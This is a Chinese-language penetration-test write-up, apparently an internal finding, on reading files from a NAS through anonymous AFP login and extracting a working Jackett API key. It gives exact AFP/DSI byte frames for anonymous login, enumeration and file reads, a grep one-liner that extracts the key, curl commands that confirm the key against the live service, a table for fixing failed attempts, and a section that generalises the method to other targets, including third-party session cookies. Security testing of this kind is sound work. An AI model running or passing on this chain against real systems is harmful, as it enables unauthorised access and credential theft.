# AFP 匿名卷 → media-guard/state.json → 现网有效 Jackett APIKey → torznab 检索/下载代理非预期调用

## 0. 一句话结论
afpd 启用 `No User Authent` 匿名 UAM 时，匿名会话可读出 `docker/media-guard/state.json`（业务服务**运行态**文件）。
media-guard 会把每次实际调用的完整 URL 原样落盘，其中内联 `jackett_apikey=<KEY>`（同一值出现 8 处）。
该 key 在现网 `:9117` **实测有效**：`t=caps` 回 3504B 正常 caps 文档、`t=search&q=ubuntu` 回 1.9MB / 649 条结果，
构成**零账号**远程调用 Jackett 聚合检索与下载代理的非预期访问（high）。

> **与 id 28157（`netatalk-afp-no-user-authent-anon-uam-zero-cred-volume-read`）的关系**：互补，非重复。
> 那条讲 AFP 协议本身 + `docker/jackett/config/Jackett/ServerConfig.json` 的**配置快照**（其 key 现网已失效，89B Invalid API Key）；
> 本条讲**运行态文件**里的 key 是**活键**，并给出活键 / 死键的确定性差分判据与 torznab 实际调用方式。
> 同一个 NAS 上两种文件会给出相反结论 —— 必须分别验证，不能拿一条的结论套另一条。

## 1. 前置条件
- 目标 afpd 开放 DSI/TCP（默认 548，实测为非标端口，先扫 `50000-60000` 区间或取资产测绘结果）。
- `GetStatus` 回显的 UAM 列表含 **`No User Authent`**（唯一开关判据；只有 `Cleartxt Passwrd/DHX2/DHCAST128` 时不成立，直接放弃，别试凭据以免触发锁定）。
- 同 host 上 Jackett `:9117` 对外可达（Kestrel；`GET /` 301 → `/UI/Dashboard`）。
- 执行机能直连：**不要走 HTTP/SOCKS 代理**——代理会改写/截断 DSI 二进制帧（AFP 全阴性），且对高位端口 HTTP 常 502（HTTP 假阴性）。
- 只读边界：AFP 侧零写零删零改名、串行 ≥3s；HTTP 侧只打 `t=caps` / `t=search` 两条读接口，不碰写接口，不跟 `/dl` 的 302。

## 2. 主链三步

### 2.1 匿名 AFP 会话（最小帧序列）
DSI 请求头 16 字节：`flags(1)=0x00 | cmd(1) | requestID(2,BE) | error/dataOffset(4,BE)=0 | dataLen(4,BE) | reserved(4)=0`；
响应 `error` 字段按**有符号 32 位**读（`struct.unpack(">i", h[4:8])`）。
`pstring = 1 字节长度 + 原始字节`（不是 C 字符串、不带 `\0`）。

```
① GetStatus   cmd=0x03 body=0f 00                                  → 确认 UAM 含 "No User Authent"（必须单独建连）
② OpenSession cmd=0x04 body=01 04 00 00 04 00                      → err=0 dlen=12
③ FPLogin     cmd=0x02 body=12 06 "AFP3.3" 0f "No User Authent"    → err=0   ★ 0x12 之后不得有 pad 字节
④ FPGetSrvrParms cmd=0x02 body=10 00                               → 登录后应看到 docker / web 等卷
⑤ FPOpenVol   cmd=0x02 body=18 00 + 01 20 + pstr("docker")         → err=0，vol_id=1（实测）
⑥ FPEnumerateExt2 逐级下钻 docker/ → 记下 media-guard 子目录的 node_id
   （body=44 00 + vol_id(2) + did(4)=2 + 09 40 + 01 40 + req_count(2)=300 + start(4)=1 + maxsize(4)=600000 + 02 00）
⑦ OpenFork    cmd=0x02 body=1a 00 + vol_id(2) + did(4)=<media-guard node_id> + 00 00 + 00 01 + 02 + pstr("state.json")
                                                                   → err=0 fork=1536（实测）
⑧ ReadExt     cmd=0x02 body=3c 00 + fork(2) + off(8)=0 + len(8)=65536
                                                                   → err=-5009（EOF）但 dlen=14948
```

要点：
- `did=3500006` 是**该实例**上 `docker/media-guard` 目录的 node id，**换目标必须自己枚举得到**，照抄必然 `-5018`。
- `-5009` 是「请求长度越过文件末尾」，**数据照样带回**：先 append `data` 再判 err，否则会稳定读到 0 字节。
- `-5003` = FPLogin 报文 0x12 后多插了 pad；`-5000` = 文件可见但匿名无读权限；`-5018` = 跨卷/权限拒绝（零重试，记不可达即止）。
- 非 UTF-8 文件名直接用枚举返回的原始 name 字节做 pstring，不要解码再编码。

### 2.2 从 state.json 提取 key
结构：`{"torrents":{<info_hash>:{name,pct,stalls,...}}, "titles":{<片名>:{attempts,links[]}}}`，
`titles[].links[]` 内联**完整 URL**：

```
http://127.0.0.1:9117/dl/torrentdownload/?jackett_apikey=<KEY>&path=<base64>
（同一 key 在 state.json 中出现 8 次，均带 jackett_apikey= 前缀）
```

提取：`grep -aoE 'jackett_apikey=[A-Za-z0-9]+' state.json.bin | sort -u`
- `127.0.0.1` 是**容器内视角**，打现网必须换成目标的 `<HOST>:9117`。
- `path=` 是 base64（含 info hash / 索引器信息），样本可能被截断或污染，以实际读到的原文为准。

### 2.3 现网验证（决定性，各 1 发）
```bash
curl -sS --noproxy '*' -o caps.xml   -w '%{http_code} %{size_download}\n' \
  "http://<HOST>:9117/api/v2.0/indexers/all/results/torznab/api?apikey=<KEY>&t=caps"
curl -sS --noproxy '*' -o search.xml -w '%{http_code} %{size_download}\n' \
  "http://<HOST>:9117/api/v2.0/indexers/all/results/torznab/api?apikey=<KEY>&t=search&q=ubuntu"
grep -c '<item>' search.xml
```

判据（实测基线）：

| key 状态 | HTTP | 正文大小 | 正文特征 |
|---|---|---|---|
| **活键** | 200 | **3504B** | `<?xml ...?><caps><server title="Jackett" /><limits default="1000" max="1000" /><searching><search available="yes" .../></searching>...` |
| **死键/旧快照** | 200 | **89B** | `<error code="100" description="Invalid API Key" />` |

★ **两条都是 HTTP 200**：只看状态码会把死键判成活键。必须比对 body 大小/内容。
活键再补一发真实检索：`t=search&q=ubuntu` → 200 / 1936403B / `grep -c "<item>"` = **649**（每条含 `<jackettindexer id="knaben">Knaben</jackettindexer>`、`<guid>https://...</guid>`）。

## 3. 为什么必须做「差分对照」
同一 host 的卷内往往同时存在多份 key：
- `docker/jackett/config/Jackett/ServerConfig.json` → 配置快照，可能是一年前备份（实测这份的 key 已失效）；
- `docker/media-guard/state.json` → 业务运行态，记录的是**服务最后一次成功调用**用的 key（实测有效）。

只验其中一个会得出错误结论。**正确做法**：把卷内能拿到的所有 key 各打一发 `t=caps`，用 3504B vs 89B 分叉判定哪个是现网在用。
本例就是典型：旧快照 key 判死、运行态 key 判活，二者在同一端点、同一时间窗内结果完全相反。

## 4. 影响面（只读观察）
- **torznab 全量检索**：`limits default="1000" max="1000"`；一次 `q=ubuntu` 回 649 条。可反复调用消耗上游索引器配额、暴露第三方站点检索能力。
- **下载代理通道**：`/dl/torrentdownload/?jackett_apikey=<KEY>&path=<base64>`。本次构造请求返回 302（需会话 cookie），按只读约束未跟跳，故"实际下发"未验证；**该端点存在本身就是绕过管理面认证的代理能力**。
- **管理面 ≠ API 面**：`GET /` 301 → `/UI/Dashboard` → 302 `/UI/Login?ReturnUrl=...`，说明现网**已设 AdminPassword**；但 APIKey 面完全绕过该认证 —— 不能因"后台有密码"就判定 API 安全。
- **延伸凭据面**：`docker/jackett/config/Jackett/Indexers/*.json`（实测枚举 214 条：147 站点 + 67 `.bak`），其中有的含 `cookieheader`（第三方 PT 站 `PHPSESSID=`）。属第三方站点凭据，跨域验证需另行授权；`.bak` 与正式文件字段常不一致（一份有 cookie、另一份为 null），两份都要看。

## 5. 失败常见原因
| 现象 | 含义 / 处理 |
|---|---|
| AFP 所有请求超时 / RST | 走了代理；`curl --noproxy '*'`、`requests trust_env=False`、`ProxyHandler({})` |
| FPLogin 回 **-5003** | 0x12 后多插了 pad；必须是 `12 06 41 46 50 ...`，不能 `12 00 06 ...` |
| ReadExt 稳定读到 0 字节 | 先 append data 再判 err（-5009 时数据仍有效） |
| OpenFork 回 **-5018** | did 猜错或跨卷；重新枚举父目录取 node_id，零重试 |
| OpenFork 回 **-5000** | 文件存在但匿名无读权限（如 `credentials.json`），记"不可达"即止 |
| `t=caps` 回 89B | **死键**（旧快照/已轮换），换另一个文件里的 key 再验；别据此判"AFP 泄露无用" |
| HTTP 全 000 / 502 | 代理对高位端口不转发；必须直连 |
| `t=caps` 200 但 `t=search` 超时 | 上游索引器慢（实测 15.82s）；`-m 60` 放宽，别当失败 |

## 6. 证伪条件
- 同一 key 打 `t=caps` 返回 89B 的 `<error code="100" description="Invalid API Key" />`；
- 或 state.json 内 `jackett_apikey` 的上下文不是 `http://127.0.0.1:9117/dl` 前缀（说明是别的服务/别的端口的 key）；
- 或 `GetStatus` 不含 `No User Authent` / FPLogin 返回 err≠0（匿名链不成立）。
任一成立，本条不适用。

## 7. 通用化：不止 Jackett
这个模式可以推广到任何「把带凭据的完整 URL 拼成字符串并落盘」的服务：
- 运行态文件（state.json / cache / queue / 失败重试队列）常比配置文件更"新"，因为写入它的是**正在跑**的进程；
- 找法：Anonymous AFP 枚举卷 → 优先读业务容器目录下的 `.json`/`.log`/`.db`/`*.py`（业务脚本里常直接写死 `JACKETT_SERVER`、`TRANS_CREDS` 等路径，可反向指出下一步读哪儿）；
- 判活永远用**一次真实只读调用**，不要用"文件里有 key"推断"key 可用"。